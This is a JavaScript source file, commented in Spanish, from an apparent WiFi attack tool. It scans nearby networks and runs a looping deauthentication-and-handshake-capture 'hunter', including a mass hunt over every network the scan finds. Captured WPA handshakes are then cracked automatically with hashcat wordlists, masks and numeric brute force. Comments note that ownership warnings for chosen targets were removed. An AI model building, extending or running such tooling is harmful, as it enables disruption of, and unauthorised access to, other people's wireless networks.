  const is73 = a => /rt73|148f:2573/.test(txt(a));
  const monitor = list.find(a => a.monitor_capable && is73(a))
    || list.find(a => a.monitor_capable && !is3070(a))
    || list.find(a => a.monitor_capable)
    || null;
  // `any` = primer adaptador WiFi (puede estar en managed y servir para
  // captura EAPOL, pero NO se usa como monitor). Antes `monitor` caía a
  // list[0]: con solo un AIC8800 (monitor_capable=false) el cazador
  // arrancaba contra una radio que no entrega RX en monitor y reintentaba
  // cada 15 s sin diagnóstico.
  const any = list[0] || null;
  // Presente en netsh = sigue en netr28ux (aún no preparado para TX WinUSB).
  const txManaged = list.find(a => is3070(a)) || null;
  const dual = !!(monitor && txManaged && monitor.guid !== txManaged.guid);
  const monitorReason = monitor ? '' : (any
    ? 'ningún adaptador anuncia modo monitor Npcap (' + (any.chipset || any.name || any.guid) + ')'
    : 'sin adaptadores WiFi');
  return { monitor, txManaged, dual, any, monitorReason };
};

// AIC8800D80 (HOCO HI34): monitor Npcap = 0 tramas (medido 2026-11-27); su vía
// real es WinUSB (aic_deauth / aic_handshake). Fuente única del detector.
window.uifipillIsAic = function (a) {
  if (!a) return false;
  return /aic8800|a69c:8d83/i.test(String(
    ((a.chipset) || '') + ' ' + ((a.name) || '') + ' ' + ((a.chipset_key) || '')));
};

// Canal 802.11 → MHz (para el panel AIC, que trabaja con frecuencia).
window.channelToFreqMhz = function (channel) {
  const ch = parseInt(channel, 10);
  if (!(ch >= 1)) return null;
  if (ch === 14) return 2484;
  if (ch <= 13) return 2407 + ch * 5;
  if (ch >= 32 && ch <= 177) return 5000 + ch * 5;
  return null;
};

// Banda de un canal 802.11: '2.4 GHz' | '5 GHz' ('' si se desconoce).
window.bandOfChannel = function (channel) {
  const f = window.channelToFreqMhz(channel);
  if (!f) return '';
  return f >= 4900 ? '5 GHz' : '2.4 GHz';
};

// Normaliza el resultado de verify_channel_rf. El backend devuelve un objeto
// {success,message,packets,beacons,dominant,target_hits,rx_alive}; el fallback
// por regex mantiene compatibilidad con el string antiguo.
window.channelVerify = function (v) {
  if (v && typeof v === 'object') return v;
  const s = String(v == null ? '' : v);
  const m = s.match(/canal dominante:\s*(\d+)\s*\((\d+) beacons,\s*(\d+) total\)/);
  const t = s.match(/beacons objetivo:\s*(\S+)/);
  const pk = s.match(/tramas:\s*(\d+)/);
  const beacons = m ? (parseInt(m[3], 10) || 0) : 0;
  return {
    success: !/^(Error|captura fallo|leer pcap|pcap|magic)/i.test(s),
    message: s,
    packets: pk ? (parseInt(pk[1], 10) || 0) : 0,
    beacons,
    dominant: m ? (parseInt(m[1], 10) || 0) : 0,
    target_hits: t && t[1] !== 'n/d' ? (parseInt(t[1], 10) || 0) : 0,
    rx_alive: pk ? (parseInt(pk[1], 10) || 0) > 0 : beacons > 0,
  };
};

// Vía medida con AIC8800D80 sola (2026-12-03): deauth + captura EAPOL +
// `.22000` + hashcat en UN paso por WinUSB (UAC). Fuente única para el panel
// AIC, el cazador, el Modo IA y el auto-ataque: nadie duplica la conversión
// canal→MHz ni la llamada. Éxito = `.cracked` real (backend), nunca simulado.
// (runAicHandshake: definido en el IIFE Linux al final del archivo)

// Prepara el RT3070 para TX raw (netr28ux → WinUSB) con UAC. No toca la
// alimentación ni hace kick FIRMWARE(8). Éxito REAL = `usb_raw_status` posterior.
window.prepareTx = async function () {
  log('[legacy] prepareTx: retirado (flujo Linux-only).', 'warn'); return { success:false, message:'Ruta Windows AIC/USB retirada; usa motor Linux.' };
};

function hunterStatus(txt) {
  const el = $('hunter-status');
  if (el) el.textContent = txt;
}
function saveHunterTarget(bssid, ssid, channel) {
  try { localStorage.setItem(HUNTER_KEY, JSON.stringify({ bssid, ssid, channel })); } catch {}
}
function clearScheduledResume() {
  if (window._hunterResumeTimer !== null && window._hunterResumeTimer !== undefined) {
    clearTimeout(window._hunterResumeTimer);
    window._hunterResumeTimer = null;
  }
  window._hunterResumeGen = (window._hunterResumeGen || 0) + 1; // invalida cadenas pendientes
}
function hunterStopBlocked() {
  return !!(window._simpleStop || window._hunterStopRequested || window._aicHuntStopRequested || window._aicCancelRequested);
}
function stopHunter(reason, silent, keepAic) {
  // F3 cont.88: limpiar pausas y reanudaciones incluso si no había cazador activo.
  clearScheduledResume();
  window._hunterPaused = false;
  window._hunterPausedAic = false;
  window._aicHuntPausedAic = false;
  if (!window._hunterActive && !window._hunterRunning) {
    // no tocar el cazador Npcap, pero igual parar el bucle AIC si estaba
    if (!keepAic && window._aicHuntActive) { try { window.stopAicHunter(); } catch (e) {} }
    return;
  }
  window._hunterActive = false;
  window._hunterPaused = false;
  window._hunterStopRequested = true; // aborta también la ráfaga en curso
  window._hunterGen = (window._hunterGen || 0) + 1; // invalida el ciclo en vuelo
  if (window._hunterTimer) { clearTimeout(window._hunterTimer); window._hunterTimer = null; }
  hunterStatus('');
  // Modo automatico AIC: detener el bucle SALVO cuando el cazador Npcap se
  // apaga solo porque no hay monitor (keepAic) o al ir a arrancar el AIC.
  if (!keepAic) { try { window.stopAicHunter(); } catch (e) {} }
  if (!silent) log('[cazador] detenido' + (reason ? ' (' + reason + ')' : '') + '.', 'warn');
}
window.stopAicHunter = function () {
  // Detener debe impedir NUEVOS ciclos/reintentos. No se puede matar un
  // `aic_fw.exe` elevado ya lanzado desde aqui sin protocolo de cancelacion
  // real del backend; no se limpia `_aicBusy` a mano para no simular que el
  // device ya se libero. `aic_lock` + `finally` restaura vendor en el script.
  clearScheduledResume();
  window._aicCancelRequested = true;
  window._aicHuntStopRequested = true;
  window._aicHuntActive = false;
  window._aicHuntPausedAic = false;
  window._hunterPaused = false;       // F3 cont.88
  window._hunterPausedAic = false;    // F3 cont.88
};
// Pausa temporal mientras hay un ataque manual: NO es un "Detener" del usuario.
function pauseHunterForAttack() {
  if (window._hunterPaused) return; // una sola pausa aunque se llame dos veces
  const hadNpcap = window._hunterActive || window._hunterRunning;
  const hadAic = window._aicHuntActive;
  if (!hadNpcap && !hadAic) return;
  window._hunterActive = false;
  window._hunterStopRequested = true;
  window._hunterGen = (window._hunterGen || 0) + 1; // el ciclo en vuelo no debe seguir TX
  if (window._hunterTimer) { clearTimeout(window._hunterTimer); window._hunterTimer = null; }
  // P1: pausar TAMBIEN el cazador AIC (si no, compite por la unica radio AIC y
  // el ataque manual se atasca esperando _aicBusy). Se reanuda al terminar.
  window._hunterPausedAic = hadAic;
  if (hadAic) window._aicHuntStopRequested = true;
  window._hunterPaused = true;
  hunterStatus('⏸ pausado por ataque');
  log('[cazador] PAUSADO durante el ataque' + (hadAic ? ' (incluye cazador AIC)' : '') + '; se reanudará al terminar.', 'info');
}
function resumeHunterIfPaused() {
  if (!window._hunterPaused) return;
  clearScheduledResume();
  const resumeToken = window._hunterResumeGen;
  const stopped = () => resumeToken !== window._hunterResumeGen || !!(
    window._simpleStop || window._hunterStopRequested || window._aicHuntStopRequested || window._aicCancelRequested
  ); // F3 cont.88
  const scheduleResume = (startFn, delayMs) => {
    if (window._hunterResumeTimer !== null && window._hunterResumeTimer !== undefined) clearTimeout(window._hunterResumeTimer);
    window._hunterResumeTimer = setTimeout(() => {
      window._hunterResumeTimer = null;
      if (stopped()) return;
      if (_attackBusy) { scheduleResume(startFn, 3000); return; } // F4 cont.88: otro ataque; no perder pausa
      startFn();
    }, delayMs);
  };
  const wasAic = window._hunterPausedAic;
  if (wasAic) {
    const t = window._aicHuntTarget;
    if (!t || !t.bssid || !window._autoHunt) { window._hunterPaused = false; window._hunterPausedAic = false; return; }
    // `pauseHunterForAttack` puso stop-requested; esto es pausa temporal, no Detener.
    window._aicHuntStopRequested = false;
    window._aicCancelRequested = false;
    // Si la radio se ocupó entre el fin del ataque y este reanude (p. ej. la
    // medición automática), reintentar en vez de perder el cazador (cont. 83),
    // pero SOLO mientras no se pida Detener (F3 cont.88).
    let tries = 0;
    const tryResume = () => {
      if (stopped()) return; // incluye cancelado/reprogramado + Detener
      if (window._aicHuntActive) return; // ya reanudado por otra vía
      if (window._aicBusy && tries < 40) { tries++; scheduleResume(tryResume, 3000); return; }
      window._hunterPaused = false;
      window._hunterPausedAic = false;
      log('[cazador-aic] reanudando tras el ataque contra ' + t.bssid + '…', 'info');
      scheduleResume(() => {
        if (stopped() || window._aicHuntActive) return;
        window.startAicHunter(t.bssid, t.ssid, t.channel);
      }, 1200);
    };
    tryResume(); return;
  }
  window._hunterPaused = false;
  window._hunterPausedAic = false;
  const t = window._hunterTarget;
  if (!t || !t.bssid) return;
  // Npcap pausado por ataque: `_hunterStopRequested` no es Detener del usuario.
  window._hunterStopRequested = false;
  log('[cazador] reanudando tras el ataque contra ' + t.bssid + '…', 'info');
  scheduleResume(() => startHunter(t.bssid, t.ssid, t.channel), 1200);
}
// E0-29 (decisión del usuario): tras capturar un handshake se lanza SOLO el
// plan de crack acotado (M-10: wordlists/reglas + máscaras ≤10^8), sin
// confirmación modal. Se registra todo en la consola y Detener lo corta.
window._autoCrackTried = window._autoCrackTried || new Set();
async function autoCrackHandshake(hashFile, ssid, bssid) {
  if (!hashFile) return null;
  // M-13: un handshake NUEVO del MISMO AP tiene la misma contraseña (solo
  // cambian los nonces). Repetir el plan cada captura gastaba 5 min de GPU
  // una y otra vez sin nueva información.
  const key = String(bssid || '').toUpperCase();
  if (key && window._autoCrackTried.has(key)) {
    log('[auto-crack] ' + key + ' ya analizado en esta sesión: mismo AP, misma clave. Se sigue cazando.', 'info');
    return null;
  }
  if (key) window._autoCrackTried.add(key);
  // 1.0.108 (M-13): la marca actúa de guarda en vuelo; si el plan NO
  // completa (timeout/detenido/error) se retira para poder reintentar en
  // esta sesión (antes quedaba «analizado» para siempre tras un corte).
  const unmarkTried = () => { if (key) window._autoCrackTried.delete(key); };
  // 1.0.105: si esto corre DENTRO de simpleAttack, la orquestación sigue viva
  // tras el crack (etapa 5 + finally): no soltar su lock ni reanudar cazador aquí.
  const orchestrating = !!window._simpleOrchestrating;
  log('[auto-crack] plan acotado sobre ' + hashFile, 'info');
  currentAttackId = 'crack_plan';
  if (!orchestrating) {
    setAttackRunning(true, 'Auto-crack (plan acotado)…');
    armAttackWatchdog();
  }
  try {
    // Registrar la espera ANTES de invocar (1.0.105): un plan sobre material
    // ya crackeado completa en milisegundos y emitía `attack-completed`
    // antes de que existiera el waiter → espera colgada sin timeout.
    const doneP = waitForAttack('crack_plan', 5 * 60 * 1000);
    const r = await window.__invoke('crack_plan_run_bg', {
      hashFile, ssid: ssid || '', bssid: bssid || '', externalGenerator: null,
      bounded: true, // 1.0.112: cap por etapa (best64 ya no se come los 5 min)
    });
    // Techo de 5 min por handshake: una pasada masiva no puede quedarse
    // horas en un solo AP. Si se agota, se cancela el plan de verdad.
    const done = await doneP;
    if (done && done.detenido) {
      unmarkTried();
      log('[auto-crack] plan detenido por el usuario (no queda marcado como analizado: podrás reintentarlo).', 'warn');
      return { success: false, detenido: true };
    }
    if (done && done.timeout) {
      // 1.0.107 drenaje: registrar la espera de la completion del plan
      // cancelado ANTES de cancelar y aguardarla (acotada). Sin esto, esa
      // completion tardía resolvía el waiter de un segundo plan en la
      // etapa 5 (mismo id `crack_plan`) y la UI se desbloqueaba con el
      // plan #2 huérfano. La marca timeout impide además el relanzado.
      const drainedP = waitForAttack('crack_plan', 60000);
      try { await window.__invoke('crack_plan_cancel'); } catch (e) {}
      const drained = await drainedP;
      unmarkTried(); // 1.0.108: el timeout no prueba que el AP esté analizado
      log('[auto-crack] plan cortado tras 5 min (límite de la pasada automática).'
        + (drained && !drained.timeout ? ' Terminación confirmada; no se relanza en este ataque.' : ' Sin confirmación de terminación en 60 s.'), 'warn');
      return { success: false, timeout: true };
    }
    const p = (done && done.p) || {};
    if (p.success) {
      const m = String(p.stdout || '').match(/CRACKED:\s*([^\r\n]+)/);
      log('[auto-crack] ✅ CONTRASEÑA ENCONTRADA: ' + (m ? m[1].trim() : 'ver .cracked'), 'ok');
    } else {
      // E0-33: veredicto honesto con lo que el plan REALMENTE hizo.
      const out = String((p && p.stdout) || '');
      const skips = (out.match(/^\[plan\] SKIP /gm) || []).length;
      const probed = (out.match(/^\[plan\] -- /gm) || []).length;
      log('[auto-crack] plan terminado sin clave · ' + ((r && r.stages) || 0) + ' etapas: ' +
          probed + ' probadas, ' + skips + ' omitidas (ya agotadas para este AP u otro motivo).', 'warn');
      if (skips) {
        // 1.0.108: detalle visible de QUÉ se saltó y cuándo (el backend ya
        // incluye la fecha del ledger en cada línea SKIP).
        out.split('\n').filter(l => /^\[plan\] SKIP /.test(l)).slice(0, 3)
          .forEach(l => log('[auto-crack] ' + l.trim(), 'info'));
        log('[auto-crack] window.crackLedgerClear() borra el registro de etapas agotadas si el material cambió.', 'info');
      }
    }
    return p;
  } catch (e) { unmarkTried(); log('[auto-crack] ' + e, 'error'); return null; }
  finally {
    // 1.0.105: con orquestación viva manda su finally (etapa 5/lock/cazador);
    // soltar aquí el lock dejaba la UI desbloqueada y sin watchdog a media
    // ejecución (medido 2026-12-10 23:17).
    if (!orchestrating) {
      if (currentAttackId === 'crack_plan') currentAttackId = null;
      setAttackRunning(false);
      // M-12: reanudar la caza dirigida tras analizar el material. Si el usuario
      // pulsó Detener durante el crack, stopHunter ya dejó _hunterPaused=false
      // y aquí NO se reanuda nada.
      resumeHunterIfPaused();
    }
  }
}

window.autoCrackHandshake = autoCrackHandshake; // accesible desde la consola/diagnóstico

// E0-33: borra el registro persistente de etapas agotadas por AP
// (%LOCALAPPDATA%\UIFIPILL\crack_ledger.json). Se usa cuando el material
// mejora de verdad (wordlist nueva con otro nombre, regla distinta) o para
// reintentar a mano lo ya agotado.
window.crackLedgerClear = async function () {
  try {
    const r = await window.__invoke('crack_ledger_clear');
    log('[crack-ledger] ' + ((r && (r.output || r.stderr)) || 'sin respuesta'), r && r.success ? 'ok' : 'warn');
    return !!(r && r.success);
  } catch (e) {
    log('[crack-ledger] ' + e, 'error');
    return false;
  }
};

// E0-34 (C1): fuerza bruta numérica por tandas con control térmico.
// Antes vivía en un script suelto de %TEMP% (fuera del repo). Ahora es comando
// backend + botones reales: guarda el avance, enfría la GPU y anota el final
// en el registro E0-33 para no repetirlo en este AP.
window.useCrackHashForBruta = function () {
  const src = valOrEmpty(($('crackx-hash') || {}).value)
    || valOrEmpty(($('crack-hash') || {}).value)
    || valOrEmpty(($('ultra-hash') || {}).value);
  if (!src) { log('[bruta] no hay hash en el crackeador: escríbelo a mano.', 'warn'); return; }
  const brutaHash = $('bruta-hash');
  if (!brutaHash) { log('[bruta] campo no disponible en la UI simple.', 'warn'); return; }
  brutaHash.value = src;
  log('[bruta] hash heredado: ' + src, 'info');
};

window.runBruteforceDigits = async function () {
  const hashFile = valOrEmpty($('bruta-hash')?.value);
  const digits = parseInt(($('bruta-digits') || {}).value, 10) || 0;
  const hint = $('bruta-hint');
  if (!hashFile) { log('[bruta] falta el .22000', 'warn'); if (hint) hint.textContent = 'Falta el .22000.'; return false; }
  if (!(digits >= 8 && digits <= 12)) { log('[bruta] dígitos fuera de 8..12 (una clave WPA tiene ≥8 caracteres)', 'warn'); if (hint) hint.textContent = 'Dígitos: entre 8 y 12.'; return false; }
  // Veredicto previo honesto: 490 kH/s es la tasa MEDIDA de esta GPU en -m 22000.
  const keyspace = Math.pow(10, digits);
  const horas = keyspace / 490000 / 3600;
  const bssid = valOrEmpty(($('ultra-bssid') || {}).value) || valOrEmpty(($('attack-bssid') || {}).value) || '';
  const ssid = (window._profile && window._profile.ssid) || valOrEmpty(($('ultra-ssid') || {}).value) || '';
  if (hint) hint.textContent = `?d×${digits}: ${keyspace.toLocaleString()} candidatas ≈ ${horas < 1 ? Math.round(horas * 60) + ' min' : horas.toFixed(1) + ' h'} de GPU pura (por tandas, con enfriamientos).`;
  if (!claimAttack('crack_bruteforce')) return false;
  showProgress(true);
  setAttackRunning(true, `Fuerza bruta ?d×${digits} por tandas.`);
  try {
    const r = await window.__invoke('crack_bruteforce_digits', { hashFile, digits, bssid: bssid || null, ssid: ssid || null });
    // El backend no relanza un espacio ya agotado para este AP (registro E0-33).
    if (r && r.already_exhausted) {
      log('[bruta] ' + (r.message || 'ya agotado'), 'warn');
      if (hint) hint.textContent = r.message || 'Ya agotado para este AP.';
      if (currentAttackId === 'crack_bruteforce') currentAttackId = null;
      setAttackRunning(false);
      showProgress(false);
      return false;
    }
    // Ya había un `.cracked` antes de empezar: nada que hacer.
    if (r && r.already_cracked) {
      log('[bruta] ya crackeado antes: ' + (r.cracked || ''), 'ok');
      if (hint) hint.textContent = 'Ya crackeado: ' + (r.cracked || '');
      if (currentAttackId === 'crack_bruteforce') currentAttackId = null;
      setAttackRunning(false);
      showProgress(false);
      return true;
    }
    log(`[bruta] lanzada: ${r.chunks_total} tanda(s) de ${r.chunk_keyspace.toLocaleString()}; empieza en la ${r.start_chunk + 1}.`, 'info');
    return true;
  } catch (e) {
    log(`[bruta] ERROR al iniciar: ${e}`, 'error');
    if (hint) hint.textContent = 'Error: ' + e;
    if (currentAttackId === 'crack_bruteforce') currentAttackId = null;
    setAttackRunning(false);
    showProgress(false);
    return false;
  }
};

window.cancelBruteforceDigits = async function () {
  try { await window.__invoke('crack_bruteforce_cancel'); } catch (e) { log('[bruta] ' + e, 'warn'); }
  return window.cancelCurrentAttack();
};

listen('attack-completed', (event) => {
  try {
    const d = event.payload || event || {};
    if (d.id === 'crack_bruteforce') {
      const hint = $('bruta-hint');
      if (hint) hint.textContent = d.stdout || (d.success ? 'Clave encontrada' : 'Sin resultado');
      log('[bruta] ' + (d.stdout || 'terminado.'), d.success ? 'ok' : 'warn');
    }
  } catch {}
});

// Salida directa de Linux (iw/wash/airodump/reaver): el backend la emite
// línea a línea mientras la ejecuta; la consola la muestra en vivo.
// airodump-ng redibuja la pantalla con ANSI (cursor home / clear); eso NO debe
// apilarse como miles de líneas nuevas: se renderiza en un panel "pantalla" que
// se sobrescribe en sitio, y no se vuelca al historial en cada frame.
const _ANSI_RE = /\x1b\[[0-9;?]*[A-Za-z]/g;
function _stripAnsi(s) { return String(s || '').replace(_ANSI_RE, ''); }
function _isTuiFrameStart(line) {
  // Inicio/refresh de pantalla de airodump-ng (cursor home / clear screen).
  return /\x1b\[(?:2J|2;1H|1;1H|H|0J)/.test(line);
}
function _hasAnsi(line) { return /\x1b\[/.test(line); }
let _linuxScreenMode = false;
let _linuxScreenBuf = '';
let _linuxScreenFlushQueued = false;
let _linuxScreenLastLog = 0;
let _linuxScreenLastTs = 0;
function _flushLinuxScreen() {
  _linuxScreenFlushQueued = false;
  const cv = $('live-cv');
  if (!cv) return;
  const panelVisible = cv.style.display !== 'none' && $('tab-attack')?.classList.contains('active');
  if (!panelVisible) return;
  // Reemplaza el contenido (pantalla en sitio), no lo apila.
  cv.textContent = '─ Salida en tiempo real (stdout/stderr del ataque) ─\n' + _linuxScreenBuf;
  queueScroll(cv);
}
function _liveScreenAppend(line, isStart) {
  const clean = _stripAnsi(line).replace(/\r/g, '');
  // Nuevo frame: airodump usa cursor-home (2;1H/H) al refrescar.
  if (isStart) _linuxScreenBuf = '';
  _linuxScreenBuf += clean + '\n';
  // Limita tamaño de pantalla viva (una pantalla de airodump es pequeña).
  if (_linuxScreenBuf.length > 16000) _linuxScreenBuf = _linuxScreenBuf.slice(-12000);
  _linuxScreenLastTs = Date.now();
  if (_linuxScreenFlushQueued) return;
  _linuxScreenFlushQueued = true;
  _scheduleFlush(_flushLinuxScreen);
}
listen('linux-output', (ev) => {
  try {
    const p = (ev && ev.payload) || {};
    const line = String(p.line || '');
    if (!line) return;
    const isErr = p.stream === 'stderr';
    const frameStart = !isErr && _isTuiFrameStart(line);
    // Modo pantalla: airodump refresca con ANSI; renderizamos en sitio.
    // Se activa en un frame-start y se mantiene mientras sigan llegando
    // líneas con ANSI (K/H/J/B/A/m...) propias del redibujado.
    if (!isErr && (frameStart || (_linuxScreenMode && _hasAnsi(line) && (Date.now() - _linuxScreenLastTs) < 3000))) {
      _linuxScreenMode = true;
      _liveScreenAppend(line, frameStart);
      // No spamear el historial: un resumen cada 5s como mucho.
      const now = Date.now();
      if (now - _linuxScreenLastLog > 5000) {
        _linuxScreenLastLog = now;
        const clean = _stripAnsi(line).trim();
        if (clean) log('[linux] (pantalla en vivo) ' + clean.slice(0, 160), 'linux');
      }
      return;
    }
    // Salida normal (no TUI): va al historial y al panel en vivo.
    if (_linuxScreenMode && (Date.now() - _linuxScreenLastTs) > 3000) _linuxScreenMode = false;
    log(`[linux${isErr ? ' err' : ''}] ${_stripAnsi(line)}`, isErr ? 'warn' : 'linux');
    liveAppend(_stripAnsi(line) + '\n', isErr ? 'stderr' : 'stdout');
  } catch (e) { /* la consola nunca debe romper el streaming */ }
});

function startHunter(bssid, ssid, channel) {
  if (!bssid) { log('[cazador] sin objetivo: no arranca.', 'warn'); return; }
  if (window._aicHuntActive) return; // el cazador AIC en bucle ya esta activo
  if (hunterStopBlocked()) { log('[cazador] no reanudar tras Detener.', 'info'); return; } // F3 cont.88
  if (attackIsBusy() || window._simpleOrchestrating) {
    log('[cazador] no arranca: hay un ataque en curso (evitando TX solapado).', 'warn');
    return;
  }
  // D-19: no se inicia TX por selección; el objetivo se registra (SSID+BSSID+
  // banda+canal) sin avisos de propiedad y se exige BSSID válido.
  Promise.resolve(window.ensureAttackTargetAuthorized({
    bssid, ssid: ssid || '', channel: parseInt(channel) || 0, source: 'cazador',
  })).then((authorized) => {
    if (!authorized) return;
    if (window._aicHuntActive) return;
    if (hunterStopBlocked()) return; // F3 cont.88
    if (attackIsBusy() || window._simpleOrchestrating) {
      log('[cazador] no arranca tras registrar el objetivo: hay un ataque en curso.', 'warn');
      return;
    }
    startHunterAuthorized(bssid, ssid, channel);
  }).catch((e) => log('[safety] error al registrar el objetivo: ' + e, 'error'));
}
function startHunterAuthorized(bssid, ssid, channel) {
  stopHunter('', true); // silencioso: el motivo ya lo loguea quien llama
  window._hunterActive = true;
  window._hunterStopRequested = false;
  window._hunterRunning = false;
  window._hunterCycle = 0;
  window._hunterMissCycles = 0;
  window._hunterTarget = { bssid, ssid: ssid || '', channel: parseInt(channel) || 0 };
  window._hunterStats = { passes: 0, frames: 0, packets: 0, eapol: 0 };
  window._simpleStop = false;
  saveHunterTarget(bssid, ssid, channel);
  hunterStatus('🐺 cazando…');
  log('[cazador] ACTIVO contra ' + bssid + (channel ? ' CH' + channel : '') + ' — deauth + captura en bucle; para con «Detener» o al capturar EAPOL.', 'warn');
  const gen = ++window._hunterGen;
  if (!window._linuxHunterCycle) {
    log('[cazador] Motor Linux no disponible; no hay cazador Npcap/Windows nativo.', 'error');
    stopHunter('sin motor Linux');
    return;
  }
  window._linuxHunter = true;
  window._linuxHunterCycle(gen);
}
async function hunterCycle(gen) {
  // Legacy Npcap hunter retirado (flujo Linux-only).
  if (!window._linuxHunterCycle) { stopHunter('sin motor Linux', true, true); return; }
  return window._linuxHunterCycle(gen);
}

window.maybeAutoHunter = function () {
  // M-09 (decisión del usuario 2026-11-23): NO reanudar la caza al abrir la
  // app ni tras reiniciar Windows. Se conserva el nombre de la función para
  // no romper el cableado/auditoría, pero ahora SOLO limpia el objetivo
  // persistido. La caza NO arranca por seleccionar red (D-19); requiere pulsar
  // Atacar (el objetivo se registra sin avisos de propiedad).
  try { localStorage.removeItem(HUNTER_KEY); } catch {}
  if (window._hunterActive) stopHunter('arranque sin reanudación automática');
  log('[cazador] sin reanudación al abrir (M-09): la caza anterior no se reanuda sola. Elige un objetivo y pulsa Atacar; con auto-caza activada seguirá en bucle tras el ataque.', 'info');
};
// Al cerrar la app tampoco debe quedar un objetivo pendiente para el próximo
// arranque (ni caza en segundo plano esperando un reinicio).
window.addEventListener('beforeunload', function () {
  try { localStorage.removeItem(HUNTER_KEY); } catch {}
  try { if (typeof stopHunter === 'function') stopHunter('cierre de la app'); } catch {}
});

// E0-29: caza masiva DINÁMICA. Los objetivos NO son una lista fija: salen del
// scan_wifi real, así que funciona con cualquier red presente en el entorno.
// (huntAllNetworks: definido en el IIFE Linux al final del archivo)

// Devolver la radio a managed al terminar un ataque (si quedó en monitor).
async function restoreRadioAfterAttack() {
  // Motor Linux: la interfaz se gestiona en WSL2 por comando; no hay radio Windows que restaurar.
  log('[radio] (Linux) sin restauración Windows tras ataque.', 'info');
}

async function recoverScanIfMonitor() {
  // Motor Linux: reintento simple de escaneo.
  try { await window.doScan({ auto: true }); } catch (e) { /* noop */ }
}

window.doScan = async function (opts = {}) {
  const auto = !!opts.auto;
  if (window._scanBusy) { if (!auto) log('Escaneo ya en curso.', 'warn'); return; }
  const btn = $('scanBtn');
  const status = $('status-txt');
  const countPill = $('count-pill');
  window._scanBusy = true;
  if (btn) { btn.disabled = true; btn.innerHTML = '<span class="spin">&#9696;</span> Escaneando…'; }
  if (status) status.textContent = 'Escaneando (motor Linux WSL2)…';
  try {
    log('[scan] Escaneando redes con motor Linux (iw)…', 'info');
    const r = await window.__invoke('linux_scan_networks');
    const nets = Array.isArray(r?.networks) ? r.networks.map(n => ({
      bssid: String(n.bssid || '').toUpperCase(),
      ssid: n.ssid || '(oculta)',
      signal: typeof n.signal === 'number' ? n.signal : 0,
      channel: n.channel || 0,
      security: n.security || 'Desconocido',
      auth: n.security || '',
      cipher: '',
      band: (n.freq && n.freq > 4000) ? '5 GHz' : '2.4 GHz',
      wps_known: !!n.wps_known,
      wps_version: n.wps_version || '',
      wps_locked: !!n.wps_locked,
      wps_seen: !!n.wps_seen,
      station_count: typeof n.station_count === 'number' && n.station_count >= 0 ? n.station_count : undefined,
      _source: 'linux'
    })) : [];
    nets.sort((a,b) => (b.signal||-999) - (a.signal||-999));
    lastNets = nets;
    window._lastScanNets = nets;
    renderScan(nets);
    if (countPill) { countPill.style.display = nets.length ? '' : 'none'; countPill.textContent = nets.length + ' redes'; }
    if (status) status.textContent = nets.length ? `Listo: ${nets.length} redes (Linux)` : 'Sin redes (Linux)';
    log(`[scan] ${nets.length} red(es) (Linux). ${r?.message || ''}`.trim(), nets.length ? 'ok' : 'warn');
    // programa medición de clientes/WPS como antes
    // 1.0.153: antes se llamaba a `scheduleAutoClientsScan`, que no existe
    // (ReferenceError capturado) → la medición automática de clientes/WPS nunca
    // arrancaba tras el escaneo. `scheduleAutoMeasure` es la función real.
    try { window.scheduleAutoMeasure(2000); } catch (e) { /* no romper scan */ }
  } catch (e) {
    log('[scan] Error: ' + e, 'error');
    if (status) status.textContent = 'Error en escaneo';
    renderScan(lastNets || []);
  } finally {
    window._scanBusy = false;
    if (btn) { btn.disabled = false; btn.innerHTML = '&#x1F50D; Escanear ahora'; }
  }
};

window.rescanNow = async function () {
  log('[rescan] Reescaneando redes…', 'info');
  try { await window.doScan(); } catch (e) { log('[rescan] ' + e, 'warn'); }
  // re-sincronizar objetivo con lo que haya quedado en pantalla (sin borrar logs)
  try { if (window.renderTargetBar) window.renderTargetBar(); } catch (e) {}
  return true;
};

function renderHeader(text) {
  let pill = $('count-pill');
  if (!pill) return;
  pill.textContent = text;
  pill.style.display = 'inline';
}

function renderRows(nets) {
  const tbody = $('net-tbody');
  if (!tbody) return;
  const sel = valOrEmpty(($('attack-bssid') || {}).value);
  const selUpper = String(sel || '').toUpperCase();
  tbody.innerHTML = rowsHtml(nets);
  if (!selUpper) return;
  // F14 cont.88: re-render no pierde la fila seleccionada.
  document.querySelectorAll('#net-tbody tr').forEach(tr => {
    if (String(tr.dataset.bssid || '').toUpperCase() === selUpper) tr.classList.add('selected');
  });
}

// Event delegation for row clicks (evita escapes rotos en onclick)
document.getElementById('net-tbody')?.addEventListener('click', function (e) {
  try {
    // E0-35/UI 2026-12-24: clic en «Clientes» despliega la fila de MACs agrupadas
    // por BSSID bajo la red (sin popup y sin cambiar de tab).
    const cc = e.target.closest('.client-count');
    if (cc) {
      e.stopPropagation();
      const key = cc.dataset.bssid || '';
      const rows = document.querySelectorAll('#net-tbody tr.client-detail-row');
      let target = null;
      rows.forEach(r => {
        if (r.dataset.detailFor === key) target = r;
        else r.style.display = 'none';
      });
      if (target) target.style.display = target.style.display === 'none' ? '' : 'none';
      return;
    }
    const tr = e.target.closest('tr');
    if (!tr || !tr.dataset.bssid) return;
    const bssid    = tr.dataset.bssid;
    const ssid     = tr.dataset.ssid || 'Red oculta';
    const signal   = parseInt(tr.dataset.signal) || 0;
    const channel  = parseInt(tr.dataset.channel) || 0;
    const security = tr.dataset.security || 'Abierta';
    selectNetwork(bssid, ssid, signal, channel, security);
  } catch (e) {
    log(`Error al seleccionar red: ${e}`, 'error');
  }
});

// ── Attack helpers: state & select ──────────────────────────────────────────
let lastNets = []; // last scan result — feeds attack BSSID dropdown

// ── E0-35/E0-36: clientes vistos por red (captura pasiva, sin TX) ───────────
// Caché BSSID -> { clients: [MAC...], seconds, route, measuredAt }. Sin entrada =
// «–» en la tabla (nunca un 0 inventado). `_clientSkips` guarda el motivo de las
// redes que NO se pudieron medir (canal no sintonizable, 0 tramas...).
window._clientCounts = window._clientCounts || {};
window._clientSkips = window._clientSkips || {};
window._clientsScanBusy = false;
window._clientsCancel = false;

// Checkbox «medir clientes» (persistido): el recuento automático se puede
// desactivar sin perder el botón manual.
window._autoClientsEnabled = function () {
  const c = $('autoClientsChk');
  return c ? !!c.checked : true;
};
(function initAutoClientsToggle() {
  const chk = $('autoClientsChk');
  if (!chk) return;
  let saved = null;
  try { saved = localStorage.getItem('uifipill.autoClients'); } catch (e) { /* sin storage */ }
  chk.checked = saved === null ? true : saved === '1';
  chk.addEventListener('change', () => {
    try { localStorage.setItem('uifipill.autoClients', chk.checked ? '1' : '0'); } catch (e) { /* sin storage */ }
    if (!chk.checked) clearAutoMeasureTimer(); // F13 cont.88
    log('[clientes] recuento automático ' + (chk.checked ? 'activado' : 'desactivado'), 'info');
  });
})();

